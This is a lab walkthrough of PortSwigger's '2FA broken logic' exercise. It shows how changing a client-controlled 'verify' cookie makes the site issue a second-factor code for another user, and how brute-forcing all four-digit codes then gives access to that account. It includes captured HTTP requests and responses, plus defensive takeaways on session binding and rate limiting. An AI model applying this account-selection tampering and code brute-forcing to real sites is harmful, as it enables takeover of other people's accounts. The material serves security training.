# 2FA broken logic

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The second-factor flow used a client-controlled `verify` cookie to select the
account that received the code. The password step created a session, and
changing `verify` from `wiener` to `carlos` made the application send the code
for Carlos's account. The code had four digits, so the recorded test used
Caido Automate to try every value. Code `1396` returned a redirect to Carlos's
account page.

## Defensive takeaways

- Bind the second-factor challenge and its verification to the authenticated
  user and the server-side session. Do not accept an account identifier from a
  client cookie.
- Rate-limit code attempts and use enough entropy to make exhaustive guessing
  impractical. Invalidate the partial session when the flow is abandoned.

## Defensive references

- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

> This lab's two-factor authentication is vulnerable because of a logic flaw.
> To solve the lab, access Carlos's account page. You also have access to the
> email server that receives your 2FA verification code.
>
> Your credentials: `wiener:peter`
>
> Victim's username: `carlos`

---

## Map the login flow

Log in with `wiener:peter` and capture the requests. The password request starts
the flow, and the application then asks for a code at `/login2`.

```http
POST /login HTTP/1.1

###
GET /login2 HTTP/2
Host: 0abe000703953b8f809f2bd0002f00de.web-security-academy.net
Cookie: session=vS5MKITjSzZWg7NdjRzyXreiicSZUvw8; verify=wiener
```

### The verify cookie names the account

The `GET /login2` request carries a `verify` cookie beside the session. The
value matches the username that entered the password step.

```http
Cookie: session=vS5MKITjSzZWg7NdjRzyXreiicSZUvw8; verify=wiener
```

### The code submission completes the flow

The last request posts the four-digit code to `/login2`.

```http
POST /login2 HTTP/2
Host: 0abe000703953b8f809f2bd0002f00de.web-security-academy.net
Cookie: session=vS5MKITjSzZWg7NdjRzyXreiicSZUvw8; verify=wiener
mfa-code=0918
```

The recorded code came from the lab email server. The code has four digits, so
it can be guessed exhaustively in a lab.

## Change the account identifier

### Capture the second-factor request

Log in with `wiener:peter` and capture the requests in Burp. The recorded
`POST /login` request carries `verify=carlos`; this is the value that selects
the victim's account for the code step.

```http
POST /login HTTP/2
Host: 0abe000703953b8f809f2bd0002f00de.web-security-academy.net
Cookie: session=z6Z1SQ40gJeIqnsILc0Ofw9TaRCk00Kc; verify=carlos
```

### Request a code for Carlos

Change `verify` to `carlos` in the `GET /login2` request. The application then
sends a code for Carlos's account. Capture the second-factor POST request.

```http
POST /login2 HTTP/1.1
Host: 0abe000703953b8f809f2bd0002f00de.web-security-academy.net
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br, zstd
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Origin: https://0abe000703953b8f809f2bd0002f00de.web-security-academy.net
Connection: close
Referer: https://0abe000703953b8f809f2bd0002f00de.web-security-academy.net/login2
Cookie: session=bpGzmK534ATMNtL0vFvNR6BbG5YmLx7u; verify=carlos
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i

mfa-code=0496
```

### Brute-force the four-digit code

Burp was too slow for 10,000 requests in the recorded run, so Caido Automate
sent the payloads. Select the number payload type from `0` to `9999` and use
four digits. The valid response was a `302 Found` with a redirect to Carlos's
account.

```http
HTTP/1.1 302 Found
Location: /my-account?id=carlos
Set-Cookie: session=VGutiGNIvQ3gplD1ZEvkbHew4etXIehl; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Content-Encoding: gzip
Connection: close
Content-Length: 0
```

The code was `1396`. Submit it in the captured login request to reach Carlos's
page.

## Lab completion

Access to Carlos's account completed the lab.

## Related notes

- [2FA simple bypass](2FA-simple-bypass.md)
- [Two-factor step bypass](../../../techniques/creds/2fa-step-bypass.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)
